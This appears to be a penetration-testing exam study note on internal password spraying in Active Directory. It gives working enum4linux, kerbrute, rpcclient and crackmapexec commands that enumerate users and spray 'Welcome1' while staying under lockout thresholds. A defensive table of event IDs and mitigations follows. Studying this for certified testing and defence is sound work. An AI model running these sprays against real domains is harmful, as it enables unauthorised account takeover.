```markdown
---
tags:
  - cpts
  - penetration-testing
  - password-spraying
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# Internal Password Spraying

> **🎯 Objective:** Understand and execute internal password spraying techniques in Active Directory environments.

## 📋 Overview

Password spraying is a method for gaining initial domain credentials by testing common passwords against a large list of usernames. This technique avoids account lockouts while maximizing the chance of success.

**Key Concepts:**
- Password Policy Knowledge
- Valid User List Enumeration
- Lockout Threshold Management
- Attack Timing Strategy

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
enum4linux -U DC_IP | grep "user:" | cut -f2 -d"[" | cut -f1 -d"]" > valid_users.txt
```

### Service-Specific Enumeration
```bash
kerbrute userenum --dc DC_IP --users-file valid_users.txt
```

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak Password Policies | High | Medium |
| Inadequate Lockout Thresholds | High | Low |
| Unmonitored Authentication Attempts | High | Medium |

### Misconfiguration Checklist
- [ ] Weak password policies
- [ ] Lack of account lockout mechanisms
- [ ] Insufficient monitoring for authentication attempts

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: rpcclient Password Spraying
```bash
for u in $(cat valid_users.txt); do 
    rpcclient -U "$u%Welcome1" -c "getusername;quit" DC_IP | grep Authority
done
```

### Attack Vector 2: Kerbrute Password Spraying
```bash
kerbrute passwordspray -d domain.local --dc DC_IP valid_users.txt Welcome1
```

### Attack Vector 3: CrackMapExec Password Spraying
```bash
crackmapexec smb DC_IP -u valid_users.txt -p Welcome1 | grep +
```

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
for user in $(cat successful_logins.log); do 
    crackmapexec smb DC_IP -u $user -p "Welcome1" --shares
done
```

### Persistence & Lateral Movement
```bash
crackmapexec smb DC_IP -u sgage -p Welcome1 --get-user-groups
```

## 🗺️ Exam Mental Model

```text
Password Spraying -> Initial Reconnaissance -> User List Preparation -> Password Selection -> Attack Execution -> Success Validation -> Documentation
```

> [!SUCCESS] Password Spraying Rule of Thumb
> Always stay below the lockout threshold and use policy-compliant passwords.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| rpcclient Spray | Event ID 4625 (failures), 4624 (success) | Monitor for sequential login attempts |
| Kerbrute Spray | Event ID 4768 (TGT requests), 4771 (Pre-auth failed) | Implement account lockout policies |
| CrackMapExec Spray | Event ID 4625 (failures), 4624 (success), 4648 (explicit logon) | Monitor for unusual authentication timing |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Know the password policy and lockout thresholds.
> 2. Use multiple tools to verify success.
> 3. Space attempts based on lockout duration.

---

## 🔗 Related Topics

- [[Password Policy Enforcement]]
- [[Account Lockout Mechanisms]]
- [[Authentication Monitoring]]

---

## 🧪 Practice

- [ ] HTB Room: PasswordSpray
- [ ] CTF Challenge: Kerberos Spray
- [ ] Reproduce exploit manually without tools
```